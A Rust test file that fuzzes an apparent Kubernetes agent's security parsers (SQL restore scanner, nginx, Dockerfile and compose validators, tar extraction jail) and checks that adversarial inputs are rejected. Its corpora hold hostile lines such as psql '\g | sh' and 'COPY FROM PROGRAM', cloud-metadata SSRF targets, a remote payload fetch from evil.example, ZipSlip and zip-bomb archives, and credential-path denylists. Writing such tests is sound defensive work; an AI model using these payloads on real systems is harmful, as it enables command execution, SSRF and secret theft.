#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]

//! Stage 7 Permanent Security Gate — Deterministic Adversarial & Chunk-Boundary Parser Fuzz Matrix.
//!
//! Exercises all 5 security-critical parsers across deterministic adversarial corpora and split
//! chunk boundaries with zero internal mocks and zero raw secret literals:
//! 1. `k8s_agent::db_ops::sql_guard::PsqlRestoreSqlScanner` (psqlscan.l parity across 1/2/3/7/64B splits)
//! 2. `k8s_agent::sysops::{nginx_parse, nginx_dns}` + `common::validate_nginx_vhost_content`
//! 3. `k8s_agent::git_deploy::dockerfile_guard` (`FROM`, `--from`, `--mount`, `--network`, directives, SSRF)
//! 4. `common::compose_guard` (Stage 7 P0 network escape, `ns:`, privileged ports, YAML anchors/dups)
//! 5. `k8s_agent::host_archive` + `k8s_agent::host_files::jail` (PAX/GNU/USTAR ZipSlip, symlinks, zip-bomb, SUID)

use std::fs;
use std::io::Write as _;
use std::net::IpAddr;
use std::path::{Path, PathBuf};

use common::{
    AgentResponse, ErrorCode, ExtractHostArchiveRequest, validate_compose_yaml_security,
    validate_nginx_vhost_content,
};
use flate2::Compression;
use flate2::write::GzEncoder;
use k8s_agent::config::AgentConfig;
use k8s_agent::config::git_deploy::DeployBuildNetwork;
use k8s_agent::db_ops::sql_guard::PsqlRestoreSqlScanner;
use k8s_agent::git_deploy::dockerfile_guard::{
    extract_dockerfile_from_images, extract_dockerfile_from_images_for_network,
};
use k8s_agent::host_files::HostFileService;
use k8s_agent::sysops::nginx_dns::{
    extract_nginx_upstream_targets, validate_resolved_upstream_addrs,
};
use k8s_agent::sysops::nginx_parse::{filter_nginx_test_stderr, parse_nginx_vhost_directives};
use tar::{Builder, EntryType, Header};
use uuid::Uuid;

struct TempDirGuard(PathBuf);

impl TempDirGuard {
    fn new(prefix: &str) -> Self {
        let dir = std::env::temp_dir().join(format!("{prefix}_{}", Uuid::new_v4()));
        fs::create_dir_all(&dir).unwrap();
        Self(dir)
    }

    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDirGuard {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

fn synthetic_agent_token() -> String {
    format!(
        "{}{}",
        concat!("k8sa_", "11111111-1111-4111-8111-111111111101_"),
        "stage7_parser_matrix_tok"
    )
}

fn scan_sql_chunked(input: &[u8], chunk_size: usize) -> Result<(), (ErrorCode, String)> {
    let mut scanner = PsqlRestoreSqlScanner::new();
    for chunk in input.chunks(chunk_size.max(1)) {
        scanner.feed(chunk)?;
    }
    scanner.finish()
}

// =============================================================================
// 1. SQL Restore Scanner (`sql_guard.rs`) — psqlscan.l Parity & Chunk-Boundary Matrix
// =============================================================================

#[test]
fn parser1_sql_guard_chunk_boundary_benign_and_adversarial_matrix() {
    let chunk_sizes = [1usize, 2, 3, 7, 64, 4096];

    // Safe realistic pg_dump SQL (nested comments, E'...', dollar tags, COPY FROM stdin with \r & \!)
    let benign_corpus: &[(&str, &[u8])] = &[
        (
            "basic_ddl_and_copy",
            b"SET standard_conforming_strings = on;\n\
              CREATE TABLE public.items (id int, body text);\n\
              /* outer /* nested \\! not meta */ still comment */\n\
              INSERT INTO public.items VALUES (1, 'hello ''world''');\n\
              INSERT INTO public.items VALUES (2, E'escaped \\' quote \\\\ ok');\n\
              INSERT INTO public.items VALUES (3, $body$line1\\!still_data\n\\copy not_meta$body$);\n\
              COPY public.items (id, body) FROM stdin;\n\
              10\tliteral\\!tab\r\n\
              11\t\\\\.\n\
              \\.\n\
              SELECT 1;\n",
        ),
        (
            "unicode_and_dollar_identifiers",
            "SELECT col$1, café_col FROM public.\"weird\"\"tbl\" WHERE id = 1e+2;\n".as_bytes(),
        ),
        (
            "double_colon_cast_and_assign",
            b"DO $fn$ BEGIN PERFORM '42'::int; END; $fn$;\n",
        ),
    ];

    for (name, sql) in benign_corpus {
        for &cs in &chunk_sizes {
            let res = scan_sql_chunked(sql, cs);
            assert!(
                res.is_ok(),
                "benign SQL '{name}' failed at chunk_size={cs}: {res:?}"
            );
        }
    }

    // Adversarial payloads MUST fail closed at EVERY chunk boundary [1, 2, 3, 7, 64, 4096]
    let overlong_tag = format!("${}$hello${}$;", "a".repeat(65), "a".repeat(65));
    let adversarial_corpus: &[(&str, &[u8])] = &[
        ("shell_bang", b"SELECT 1;\n\\! id\n"),
        ("g_pipe", b"SELECT 1 \\g | sh\n"),
        ("o_pipe", b"\\o | sh\nSELECT 1;\n"),
        ("backslash_copy", b"\\copy t FROM PROGRAM 'id'\n"),
        ("backslash_include", b"\\i /etc/passwd\n"),
        ("backslash_write", b"\\w /tmp/pwn.sql\n"),
        ("bare_cr_outside_quote", b"SELECT 1;\rSELECT 2;\n"),
        ("bare_cr_hiding_meta", b"SELECT 1;\r\\! id\n"),
        ("copy_from_program", b"COPY t FROM PROGRAM 'id';\n"),
        ("copy_to_file", b"COPY t TO '/tmp/out';\n"),
        ("copy_query_paren", b"COPY (SELECT 1) TO STDOUT;\n"),
        ("copy_from_file", b"COPY t FROM '/etc/passwd';\n"),
        (
            "copy_binary_flag",
            b"COPY t FROM stdin WITH (FORMAT binary);\n",
        ),
        ("copy_binary_bare", b"COPY t FROM stdin BINARY;\n"),
        (
            "copy_format_dollar",
            b"COPY t FROM stdin WITH (FORMAT $$binary$$);\n",
        ),
        (
            "copy_format_quoted_binary",
            b"COPY t FROM stdin WITH (FORMAT 'binary');\n",
        ),
        ("number_adjacent_escape_e", b"SELECT 1e'\\' ; \\! id\n"),
        ("number_exp_dash_comment", b"SELECT 1e-- '\n\\! id\n"),
        ("number_adjacent_single_quote", b"SELECT 123'abc';\n"),
        ("number_adjacent_dollar", b"SELECT 0x1a$tag$x$tag$;\n"),
        ("positional_param_adjacent_quote", b"SELECT $1'x';\n"),
        ("psql_var_builtin_dbname", b"SELECT :DBNAME;\n"),
        ("psql_var_builtin_user", b"SELECT :USER;\n"),
        ("psql_var_quoted_single", b"SELECT :'myvar';\n"),
        ("psql_var_quoted_double", b"SELECT :\"myvar\";\n"),
        ("psql_var_adjacent_quote", b"SELECT :foo'bar';\n"),
        (
            "unicode_u_amp_odd_backslash_escape",
            b"SELECT U&'d\\0061\\'; \\! id\n",
        ),
        ("unicode_u_amp_ident_meta", b"SELECT U&\"tbl\" ; \\! id\n"),
        ("odd_backslash_in_non_e_quote", b"SELECT 'abc\\'; \\! id\n"),
        (
            "non_ascii_ident_followed_by_e_quote",
            "SELECT éE'\\' ; \\! id\n".as_bytes(),
        ),
        (
            "dollar_ident_followed_by_e_quote",
            b"SELECT a$E'\\' ; \\! id\n",
        ),
        ("overlong_dollar_tag_65b", overlong_tag.as_bytes()),
        ("unterminated_dollar_tag", b"SELECT $unterm"),
        ("unterminated_dollar_quote", b"SELECT $t$body without close"),
        ("unterminated_single_quote", b"SELECT 'unterminated"),
        ("unterminated_block_comment", b"/* unclosed /* nested */"),
        ("unterminated_copy_data", b"COPY t FROM stdin;\n1\thello\n"),
    ];

    for (name, sql) in adversarial_corpus {
        for &cs in &chunk_sizes {
            let res = scan_sql_chunked(sql, cs);
            assert!(
                res.is_err(),
                "adversarial SQL '{name}' MUST fail closed at chunk_size={cs}"
            );
        }
        // Exhaustive every-2-chunk split point verification for short adversarial inputs
        if sql.len() <= 80 {
            for split_at in 1..sql.len() {
                let mut sc = PsqlRestoreSqlScanner::new();
                let r = sc
                    .feed(&sql[..split_at])
                    .and_then(|()| sc.feed(&sql[split_at..]))
                    .and_then(|()| sc.finish());
                assert!(
                    r.is_err(),
                    "adversarial SQL '{name}' bypassed 2-chunk split at byte {split_at}"
                );
            }
        }
    }
}

// =============================================================================
// 2. Nginx Vhost Directive & Upstream DNS/SSRF Parsers (`nginx_parse`, `nginx_dns`)
// =============================================================================

#[test]
fn parser2_nginx_directives_ssrf_and_stderr_filtering_matrix() {
    // Valid reverse proxy vhost parses cleanly and extracts expected upstream
    let safe_vhost = "\
        upstream app_backend {\n\
            server 127.0.0.1:3000;\n\
        }\n\
        server {\n\
            listen 443 ssl;\n\
            server_name app.example.com;\n\
            ssl_certificate /etc/letsencrypt/live/app.example.com/fullchain.pem;\n\
            location / {\n\
                proxy_pass http://app_backend;\n\
            }\n\
        }\n";
    validate_nginx_vhost_content(safe_vhost).unwrap();
    let parsed = parse_nginx_vhost_directives(safe_vhost);
    assert_eq!(parsed.server_names, vec!["app.example.com"]);
    assert_eq!(parsed.listens, vec!["443 ssl"]);
    assert_eq!(parsed.proxy_passes, vec!["http://app_backend"]);

    let targets = extract_nginx_upstream_targets(safe_vhost).unwrap();
    assert_eq!(targets, vec![("127.0.0.1".to_owned(), 3000)]);
    validate_resolved_upstream_addrs("127.0.0.1", 3000, &["127.0.0.1".parse().unwrap()]).unwrap();

    // Dangerous Nginx directives MUST be rejected by validate_nginx_vhost_content
    let bad_vhosts: &[(&str, &str)] = &[
        (
            "lua_exec",
            "server { location / { content_by_lua_block { os.execute('id') } } }",
        ),
        (
            "load_module",
            "load_module modules/ngx_evil.so; server { listen 80; }",
        ),
        ("include_shadow", "server { include /etc/shadow; }"),
        ("perl_set", "server { perl_set $x 'sub { `id` }'; }"),
        ("js_import", "js_import evil.js; server { listen 80; }"),
        (
            "proxy_pass_imds",
            "server { location / { proxy_pass http://169.254.169.254/latest/; } }",
        ),
        (
            "proxy_pass_unix_sock",
            "server { location / { proxy_pass http://unix:/var/run/docker.sock:; } }",
        ),
        (
            "proxy_pass_var_ssrf",
            "server { location / { proxy_pass http://$arg_target; } }",
        ),
        (
            "ssl_key_etc_shadow",
            "server { ssl_certificate_key /etc/shadow; }",
        ),
        ("nul_byte", "server { listen 80;\0 }"),
    ];
    for (name, cfg) in bad_vhosts {
        assert!(
            validate_nginx_vhost_content(cfg).is_err(),
            "dangerous nginx vhost '{name}' MUST fail closed"
        );
    }

    // Malformed / unparseable upstream targets MUST fail closed in extract_nginx_upstream_targets
    let bad_upstreams: &[(&str, &str)] = &[
        (
            "missing_proxy_pass_arg",
            "server { location / { proxy_pass ; } }",
        ),
        (
            "extra_proxy_pass_arg",
            "server { location / { proxy_pass http://127.0.0.1:8080 extra; } }",
        ),
        ("missing_upstream_server", "upstream u { server ; }"),
        (
            "unix_upstream_server",
            "upstream u { server unix:/var/run/docker.sock; }",
        ),
        (
            "non_http_scheme_proxy_pass",
            "server { location / { proxy_pass ftp://127.0.0.1:21; } }",
        ),
        (
            "empty_http_proxy_pass",
            "server { location / { proxy_pass http://; } }",
        ),
    ];
    for (name, cfg) in bad_upstreams {
        assert!(
            extract_nginx_upstream_targets(cfg).is_err(),
            "malformed nginx upstream '{name}' MUST fail closed"
        );
    }

    // Resolved IP SSRF / sensitive-port denylist checks
    let blocked_resolved: &[(&str, u16, &str)] = &[
        ("aws_imds_v4", 80, "169.254.169.254"),
        ("aws_imds_siit_v6", 80, "::ffff:169.254.169.254"),
        ("aws_imds_ula_v6", 80, "fd00:ec2::254"),
        ("link_local_v6", 80, "fe80::1"),
        ("docker_daemon_2375", 2375, "127.0.0.1"),
        ("docker_tls_2376", 2376, "::1"),
        ("etcd_2379", 2379, "127.0.0.1"),
        ("kube_apiserver_6443", 6443, "127.0.0.1"),
        ("control_plane_8080", 8080, "127.0.0.1"),
        ("control_plane_mesh_8081", 8081, "127.0.0.1"),
        ("control_plane_mtls_8443", 8443, "::1"),
        ("agent_health_9100", 9100, "127.0.0.1"),
    ];
    for (name, port, ip_str) in blocked_resolved {
        let ip: IpAddr = ip_str.parse().unwrap();
        assert!(
            validate_resolved_upstream_addrs("evil.test", *port, &[ip]).is_err(),
            "resolved upstream '{name}' ({ip_str}:{port}) MUST fail closed"
        );
    }
    assert!(validate_resolved_upstream_addrs("empty.test", 8080, &[]).is_err());

    // filter_nginx_test_stderr strips unrelated host paths and keeps target vhost diagnostics
    let stderr = "nginx: [emerg] invalid directive in /etc/nginx/sites-available/app.conf:4\n\
                  nginx: [warn] secret leak in /etc/nginx/sites-available/other-tenant.conf:9\n\
                  nginx: configuration file /etc/nginx/nginx.conf test failed\n";
    let filtered = filter_nginx_test_stderr(
        stderr,
        Path::new("/etc/nginx/sites-available/app.conf"),
        Some(Path::new("/etc/nginx/sites-enabled/app.conf")),
    );
    assert!(filtered.contains("app.conf:4"));
    assert!(
        !filtered.contains("other-tenant.conf"),
        "unrelated tenant vhost path leaked in stderr filter: {filtered}"
    );
}

// =============================================================================
// 3. Dockerfile Security Guard (`dockerfile_guard.rs`)
// =============================================================================

#[test]
fn parser3_dockerfile_guard_adversarial_matrix() {
    // Safe multi-stage Dockerfile extracts ONLY external images (omitting local alias `builder`)
    let safe_df = "\
        FROM rust:1.85-alpine AS builder\n\
        RUN --network=none cargo build --release\n\
        FROM alpine:3.20\n\
        COPY --from=builder /app/bin /usr/local/bin/app\n";
    let imgs = extract_dockerfile_from_images(safe_df).unwrap();
    assert_eq!(imgs, vec!["rust:1.85-alpine", "alpine:3.20"]);

    // Network parity: --network=default rejected under None, allowed under Default; host ALWAYS rejected
    let df_net_default = "FROM alpine:3.20\nRUN --network=default echo ok\n";
    assert!(
        extract_dockerfile_from_images_for_network(df_net_default, DeployBuildNetwork::None)
            .is_err()
    );
    assert!(
        extract_dockerfile_from_images_for_network(df_net_default, DeployBuildNetwork::Default)
            .is_ok()
    );
    let df_net_host = "FROM alpine:3.20\nRUN --network=host id\n";
    assert!(
        extract_dockerfile_from_images_for_network(df_net_host, DeployBuildNetwork::Default)
            .is_err()
    );

    // Adversarial Dockerfiles that MUST fail closed
    let bad_dockerfiles: &[(&str, &str)] = &[
        (
            "syntax_frontend_hijack",
            "# syntax=evil.reg/custom-frontend:1\nFROM alpine:3.20\n",
        ),
        (
            "bom_syntax_hijack",
            "\u{feff}# syntax=docker/dockerfile:1\nFROM alpine:3.20\n",
        ),
        ("non_backslash_escape", "# escape=`\nFROM alpine:3.20\n"),
        ("onbuild_trigger", "FROM alpine:3.20\nONBUILD RUN id\n"),
        (
            "remote_add_http_imds",
            "FROM alpine:3.20\nADD http://169.254.169.254/latest/meta-data /tmp/m\n",
        ),
        (
            "remote_add_https",
            "FROM alpine:3.20\nADD https://evil.example/payload.sh /tmp/p.sh\n",
        ),
        (
            "remote_add_git",
            "FROM alpine:3.20\nADD git@github.com:org/repo.git /src\n",
        ),
        (
            "mount_bind_forbidden",
            "FROM alpine:3.20\nRUN --mount=type=bind,from=busybox:1.36,source=/bin,target=/mnt/bin echo ok\n",
        ),
        (
            "mount_cache_external_from_forbidden",
            "FROM alpine:3.20\nRUN --mount=type=cache,from=busybox:1.36,source=/var/cache,target=/cache echo ok\n",
        ),
        (
            "mount_ssh_agent",
            "FROM alpine:3.20\nRUN --mount=type=ssh git clone x\n",
        ),
        (
            "mount_secret",
            "FROM alpine:3.20\nRUN --mount=type=secret,id=aws cat /run/secrets/aws\n",
        ),
        (
            "from_registry_var_interp",
            "ARG REG=evil.io\nFROM ${REG}/alpine:3.20\n",
        ),
        (
            "copy_from_var_interp",
            "FROM alpine:3.20\nCOPY --from=$EXT_IMG /a /b\n",
        ),
        (
            "run_mount_bind_from_var",
            "FROM alpine:3.20\nRUN --mount=type=bind,from=$EXT,source=/,target=/mnt ls\n",
        ),
        (
            "env_http_proxy_poison",
            "FROM alpine:3.20\nENV HTTP_PROXY=http://169.254.169.254:80\n",
        ),
        (
            "env_all_proxy_poison",
            "FROM alpine:3.20\nENV all_proxy=socks5://127.0.0.1:1080\n",
        ),
        (
            "quoted_network_host",
            "FROM alpine:3.20\nRUN --network=\"host\" id\n",
        ),
        (
            "multiline_escape_network_host",
            "FROM alpine:3.20\nRUN \\\n  --network=host id\n",
        ),
    ];

    for (name, df) in bad_dockerfiles {
        assert!(
            extract_dockerfile_from_images(df).is_err(),
            "adversarial Dockerfile '{name}' MUST fail closed"
        );
    }

    // External image referenced via COPY --from IS extracted for policy checks
    let multi_src = "\
        FROM alpine:3.20\n\
        COPY --from=ghcr.io/org/tools:1.0 /bin/tool /usr/local/bin/tool\n\
        RUN --mount=type=cache,target=/cache echo ok\n";
    let extracted = extract_dockerfile_from_images(multi_src).unwrap();
    assert!(extracted.contains(&"ghcr.io/org/tools:1.0".to_owned()));
    assert!(extracted.contains(&"alpine:3.20".to_owned()));
}

// =============================================================================
// 4. Docker Compose v2 Security Guard (`common::compose_guard`)
// =============================================================================

#[test]
fn parser4_compose_guard_network_escape_ports_and_yaml_traps_matrix() {
    // Stage 7 P0: every top-level network escape & service ns: escape MUST fail closed
    let rejected_composes: &[(&str, &str)] = &[
        (
            "top_network_name_host",
            "services:\n  app:\n    image: nginx:1.27\n    networks:\n      - esc\nnetworks:\n  esc:\n    name: host\n",
        ),
        (
            "top_network_external_name_host",
            "services:\n  app:\n    image: nginx:1.27\nnetworks:\n  esc:\n    external:\n      name: host\n",
        ),
        (
            "top_network_name_container_prefix",
            "services:\n  app:\n    image: nginx:1.27\nnetworks:\n  esc:\n    name: container:target\n",
        ),
        (
            "top_network_name_ns_prefix",
            "services:\n  app:\n    image: nginx:1.27\nnetworks:\n  esc:\n    name: ns:host\n",
        ),
        (
            "top_network_name_interpolation",
            "services:\n  app:\n    image: nginx:1.27\nnetworks:\n  esc:\n    name: \"${NET_NAME}\"\n",
        ),
        (
            "top_network_name_non_string",
            "services:\n  app:\n    image: nginx:1.27\nnetworks:\n  esc:\n    name: 12345\n",
        ),
        (
            "top_network_driver_opts_non_empty",
            "services:\n  app:\n    image: nginx:1.27\nnetworks:\n  esc:\n    driver: bridge\n    driver_opts:\n      com.docker.network.bridge.name: docker0\n",
        ),
        (
            "top_network_driver_host",
            "services:\n  app:\n    image: nginx:1.27\nnetworks:\n  esc:\n    driver: host\n",
        ),
        (
            "service_network_mode_ns",
            "services:\n  app:\n    image: nginx:1.27\n    network_mode: \"ns:/proc/1/ns/net\"\n",
        ),
        (
            "service_pid_ns",
            "services:\n  app:\n    image: nginx:1.27\n    pid: \"ns:host\"\n",
        ),
        (
            "service_ipc_host",
            "services:\n  app:\n    image: nginx:1.27\n    ipc: host\n",
        ),
        (
            "port_interpolation_short",
            "services:\n  app:\n    image: nginx:1.27\n    ports:\n      - \"${HOST_PORT}:8080\"\n",
        ),
        (
            "port_interpolation_long",
            "services:\n  app:\n    image: nginx:1.27\n    ports:\n      - target: 8080\n        published: \"$HOST_PORT\"\n",
        ),
        (
            "yaml_duplicate_service_key",
            "services:\n  app:\n    image: nginx:1.27\n  app:\n    image: alpine:3.20\n",
        ),
        (
            "yaml_anchor_alias_blocked",
            "x-base: &base\n  privileged: true\nservices:\n  app:\n    <<: *base\n    image: nginx:1.27\n",
        ),
        (
            "service_privileged_true",
            "services:\n  app:\n    image: nginx:1.27\n    privileged: true\n",
        ),
        (
            "service_cap_sys_admin",
            "services:\n  app:\n    image: nginx:1.27\n    cap_add:\n      - SYS_ADMIN\n",
        ),
        (
            "service_devices_blocked",
            "services:\n  app:\n    image: nginx:1.27\n    devices:\n      - /dev/sda:/dev/sda\n",
        ),
        (
            "unicode_control_char_in_key",
            "services:\n  \"app\u{0007}\":\n    image: nginx:1.27\n",
        ),
        (
            "bare_cr_comment_smuggle",
            "services:\n  app:\n    image: nginx:1.27\n    # c\r    network_mode: host\n",
        ),
        (
            "unicode_nel_comment_smuggle",
            "services:\n  app:\n    image: nginx:1.27\n    # c\u{0085}    network_mode: host\n",
        ),
        (
            "unicode_ls_comment_smuggle",
            "services:\n  app:\n    image: nginx:1.27\n    # c\u{2028}    network_mode: host\n",
        ),
        (
            "unicode_ps_comment_smuggle",
            "services:\n  app:\n    image: nginx:1.27\n    # c\u{2029}    network_mode: host\n",
        ),
        (
            "utf8_bom_networks_smuggle",
            "\u{FEFF}networks:\n  esc:\n    name: host\nservices:\n  app:\n    image: nginx:1.27\n",
        ),
        (
            "unknown_top_level_key",
            "unknown_root:\n  x: 1\nservices:\n  app:\n    image: nginx:1.27\n",
        ),
        (
            "non_object_top_level_network",
            "services:\n  app:\n    image: nginx:1.27\nnetworks:\n  esc: host\n",
        ),
        (
            "service_networks_seq_host",
            "services:\n  app:\n    image: nginx:1.27\n    networks:\n      - host\n",
        ),
        (
            "service_networks_map_ns",
            "services:\n  app:\n    image: nginx:1.27\n    networks:\n      ns:1:\n",
        ),
        (
            "service_networks_dollar_interp",
            "services:\n  app:\n    image: nginx:1.27\n    networks:\n      - \"${HOST_NET}\"\n",
        ),
    ];

    for (name, yaml) in rejected_composes {
        assert!(
            validate_compose_yaml_security(yaml).is_err(),
            "adversarial compose '{name}' MUST fail closed"
        );
    }

    // Privileged host ports (< 1024) are accurately flagged; unprivileged (>= 1024) are not
    let priv_yaml = "services:\n  web:\n    image: nginx:1.27\n    ports:\n      - \"80:8080\"\n      - \"0.0.0.0:443:8443/tcp\"\n      - \"[::1]:53:5353/udp\"\n      - target: 9000\n        published: 25\n";
    let priv_rep = validate_compose_yaml_security(priv_yaml).unwrap();
    assert!(priv_rep.has_privileged_ports());
    assert_eq!(priv_rep.privileged_ports, vec![25, 53, 80, 443]);

    let unpriv_yaml = "services:\n  web:\n    image: nginx:1.27\n    ports:\n      - \"8080:80\"\n      - \"127.0.0.1:8443:443\"\n      - target: 80\n        published: 1024\n";
    let unpriv_rep = validate_compose_yaml_security(unpriv_yaml).unwrap();
    assert!(!unpriv_rep.has_privileged_ports());
    assert!(unpriv_rep.privileged_ports.is_empty());
}

// =============================================================================
// 5. Host Archive & Path Jail (`host_archive.rs`, `host_files/jail.rs`)
// =============================================================================

fn build_raw_tar_header(name: &str, typeflag: u8, size: u64, mode: u32) -> [u8; 512] {
    let mut blk = [0u8; 512];
    let nb = name.as_bytes();
    let nlen = nb.len().min(100);
    blk[..nlen].copy_from_slice(&nb[..nlen]);
    let mode_s = format!("{mode:07o}\0");
    blk[100..108].copy_from_slice(mode_s.as_bytes());
    blk[108..116].copy_from_slice(b"0000000\0");
    blk[116..124].copy_from_slice(b"0000000\0");
    let size_s = format!("{size:011o}\0");
    blk[124..136].copy_from_slice(size_s.as_bytes());
    blk[136..148].copy_from_slice(b"00000000000\0");
    blk[148..156].copy_from_slice(b"        ");
    blk[156] = typeflag;
    blk[257..263].copy_from_slice(b"ustar\0");
    blk[263..265].copy_from_slice(b"00");
    let cksum: u32 = blk.iter().map(|&b| u32::from(b)).sum();
    let cksum_s = format!("{cksum:06o}\0 ");
    blk[148..156].copy_from_slice(cksum_s.as_bytes());
    blk
}

fn append_raw_tar_entry(
    tar_bytes: &mut Vec<u8>,
    name: &str,
    typeflag: u8,
    payload: &[u8],
    mode: u32,
) {
    let hdr = build_raw_tar_header(name, typeflag, payload.len() as u64, mode);
    tar_bytes.extend_from_slice(&hdr);
    tar_bytes.extend_from_slice(payload);
    let rem = payload.len() % 512;
    if rem != 0 {
        tar_bytes.resize(tar_bytes.len() + (512 - rem), 0);
    }
}

fn gzip_bytes(raw: &[u8]) -> Vec<u8> {
    let mut enc = GzEncoder::new(Vec::new(), Compression::fast());
    enc.write_all(raw).unwrap();
    enc.finish().unwrap()
}

fn write_tar_gz_file(path: &Path, tar_bytes: &[u8]) {
    let mut raw = tar_bytes.to_vec();
    raw.resize(raw.len() + 1024, 0); // EOF double zero block
    fs::write(path, gzip_bytes(&raw)).unwrap();
}

fn make_file_service(allowed_root: &Path) -> HostFileService {
    let token = synthetic_agent_token();
    let cfg = AgentConfig::from_vars([
        (
            "CONTROL_PLANE_URL",
            "wss://cp.internal:8080/api/v1/agents/tunnel",
        ),
        ("AGENT_AUTH_TOKEN", token.as_str()),
        ("AGENT_HOSTNAME", "edge-fuzz-01"),
        ("AGENT_OS_PAGE_SIZE", "4096"),
        ("AGENT_ALLOWED_FILE_ROOTS", &allowed_root.to_string_lossy()),
    ])
    .unwrap();
    HostFileService::from_agent_config(&cfg)
}

#[tokio::test]
async fn parser5_host_archive_and_jail_adversarial_matrix() {
    let tmp = TempDirGuard::new("s7_archive_jail");
    let root = tmp.path().join("jailed_root");
    fs::create_dir_all(&root).unwrap();
    let svc = make_file_service(&root);

    // 5a. HostFileJail permanent denylist + traversal + temp-prefix + NUL rejections
    let jail = svc.jail();
    for bad_path in [
        "/etc/shadow",
        "/etc/shadow.bak",
        "/etc/sudoers~",
        "/proc/self/environ",
        "/root/.ssh/id_rsa",
        "/etc/k8s-agent/token",
        "/var/lib/k8s-agent/state",
        &format!("{}/../escape.txt", root.to_string_lossy()),
        &format!("{}/.k8sagents-tmp-123", root.to_string_lossy()),
        &format!("{}/bad\0name.txt", root.to_string_lossy()),
    ] {
        assert!(
            jail.resolve_path(bad_path, false).is_err(),
            "HostFileJail MUST reject '{bad_path}'"
        );
    }

    // 5b. Adversarial .tar.gz archives MUST all fail closed on HostFileService::extract_archive
    let dest_dir = root.join("out");
    fs::create_dir_all(&dest_dir).unwrap();

    // Case 1: USTAR ZipSlip (`../escaped.txt`)
    let mut ustar_slip = Vec::new();
    append_raw_tar_entry(&mut ustar_slip, "../escaped.txt", b'0', b"pwn", 0o644);
    let slip_gz = root.join("ustar_slip.tar.gz");
    write_tar_gz_file(&slip_gz, &ustar_slip);

    // Case 2: Absolute path USTAR (`/tmp/abs_pwn.txt`)
    let mut abs_tar = Vec::new();
    append_raw_tar_entry(&mut abs_tar, "/tmp/abs_pwn.txt", b'0', b"pwn", 0o644);
    let abs_gz = root.join("abs_path.tar.gz");
    write_tar_gz_file(&abs_gz, &abs_tar);

    // Case 3: PAX extended header (`'x'`) path override traversal (`../pax_escape.txt`)
    let mut pax_slip = Vec::new();
    let pax_rec = "23 path=../pax_escape.txt\n";
    append_raw_tar_entry(
        &mut pax_slip,
        "PaxHeader/innocent",
        b'x',
        pax_rec.as_bytes(),
        0o644,
    );
    append_raw_tar_entry(&mut pax_slip, "innocent.txt", b'0', b"pwn", 0o644);
    let pax_slip_gz = root.join("pax_slip.tar.gz");
    write_tar_gz_file(&pax_slip_gz, &pax_slip);

    // Case 4: Oversized PAX header (`> 8 KiB` heap-OOM DoS guard)
    let mut pax_oom = Vec::new();
    let big_pax = vec![b'x'; 10 * 1024];
    append_raw_tar_entry(&mut pax_oom, "PaxHeader/oom", b'x', &big_pax, 0o644);
    append_raw_tar_entry(&mut pax_oom, "ok.txt", b'0', b"hi", 0o644);
    let pax_oom_gz = root.join("pax_oom.tar.gz");
    write_tar_gz_file(&pax_oom_gz, &pax_oom);

    // Case 5: Oversized GNU LongName (`'L'`, `> 4 KiB` heap-OOM guard)
    let mut gnu_oom = Vec::new();
    let big_gnu = vec![b'a'; 5 * 1024];
    append_raw_tar_entry(&mut gnu_oom, "././@LongLink", b'L', &big_gnu, 0o644);
    append_raw_tar_entry(&mut gnu_oom, "ok.txt", b'0', b"hi", 0o644);
    let gnu_oom_gz = root.join("gnu_oom.tar.gz");
    write_tar_gz_file(&gnu_oom_gz, &gnu_oom);

    // Case 6: Symlink entry inside archive
    let sym_gz = root.join("symlink.tar.gz");
    {
        let mut enc = GzEncoder::new(Vec::new(), Compression::fast());
        {
            let mut b = Builder::new(&mut enc);
            let mut hdr = Header::new_gnu();
            hdr.set_entry_type(EntryType::Symlink);
            hdr.set_size(0);
            hdr.set_mode(0o777);
            hdr.set_cksum();
            b.append_link(&mut hdr, "evil_link", "/etc/passwd").unwrap();
            b.finish().unwrap();
        }
        fs::write(&sym_gz, enc.finish().unwrap()).unwrap();
    }

    // Case 7: Hardlink entry inside archive
    let hard_gz = root.join("hardlink.tar.gz");
    {
        let mut enc = GzEncoder::new(Vec::new(), Compression::fast());
        {
            let mut b = Builder::new(&mut enc);
            let mut hdr = Header::new_gnu();
            hdr.set_entry_type(EntryType::Link);
            hdr.set_size(0);
            hdr.set_mode(0o644);
            hdr.set_cksum();
            b.append_link(&mut hdr, "evil_hard", "/etc/shadow").unwrap();
            b.finish().unwrap();
        }
        fs::write(&hard_gz, enc.finish().unwrap()).unwrap();
    }

    // Case 8: Gzip zip bomb (single entry claiming > MAX_HOST_ARCHIVE_SINGLE_FILE_BYTES via highly compressible zeros)
    let bomb_gz = root.join("zip_bomb.tar.gz");
    {
        let mut enc = GzEncoder::new(Vec::new(), Compression::best());
        let big_size: u64 = 70 * 1024 * 1024; // 70 MiB > 64 MiB single-file cap
        let hdr = build_raw_tar_header("bomb.bin", b'0', big_size, 0o644);
        enc.write_all(&hdr).unwrap();
        let zero_chunk = vec![0u8; 64 * 1024];
        let mut remaining = big_size;
        while remaining > 0 {
            let n = remaining.min(zero_chunk.len() as u64) as usize;
            enc.write_all(&zero_chunk[..n]).unwrap();
            remaining -= n as u64;
        }
        enc.write_all(&[0u8; 1024]).unwrap();
        fs::write(&bomb_gz, enc.finish().unwrap()).unwrap();
    }

    for (label, archive_path) in [
        ("ustar_slip", &slip_gz),
        ("abs_path", &abs_gz),
        ("pax_slip", &pax_slip_gz),
        ("pax_oom", &pax_oom_gz),
        ("gnu_oom", &gnu_oom_gz),
        ("symlink", &sym_gz),
        ("hardlink", &hard_gz),
        ("zip_bomb", &bomb_gz),
    ] {
        let resp = svc
            .extract_archive(ExtractHostArchiveRequest {
                archive_path: archive_path.to_string_lossy().into_owned(),
                destination_dir: dest_dir.to_string_lossy().into_owned(),
                overwrite: true,
            })
            .await;
        assert!(
            matches!(resp, AgentResponse::Error { .. }),
            "adversarial archive '{label}' MUST fail closed, got {resp:?}"
        );
    }

    // Ensure no ZipSlip file escaped outside dest_dir
    assert!(!root.join("escaped.txt").exists());
    assert!(!root.join("pax_escape.txt").exists());

    // 5c. SUID/SGID/sticky mode bits (0o6755) are sanitized cleanly on valid archive extraction
    let mut suid_tar = Vec::new();
    append_raw_tar_entry(
        &mut suid_tar,
        "bin/helper.sh",
        b'0',
        b"#!/bin/sh\necho ok\n",
        0o6755,
    );
    let suid_gz = root.join("suid_safe.tar.gz");
    write_tar_gz_file(&suid_gz, &suid_tar);
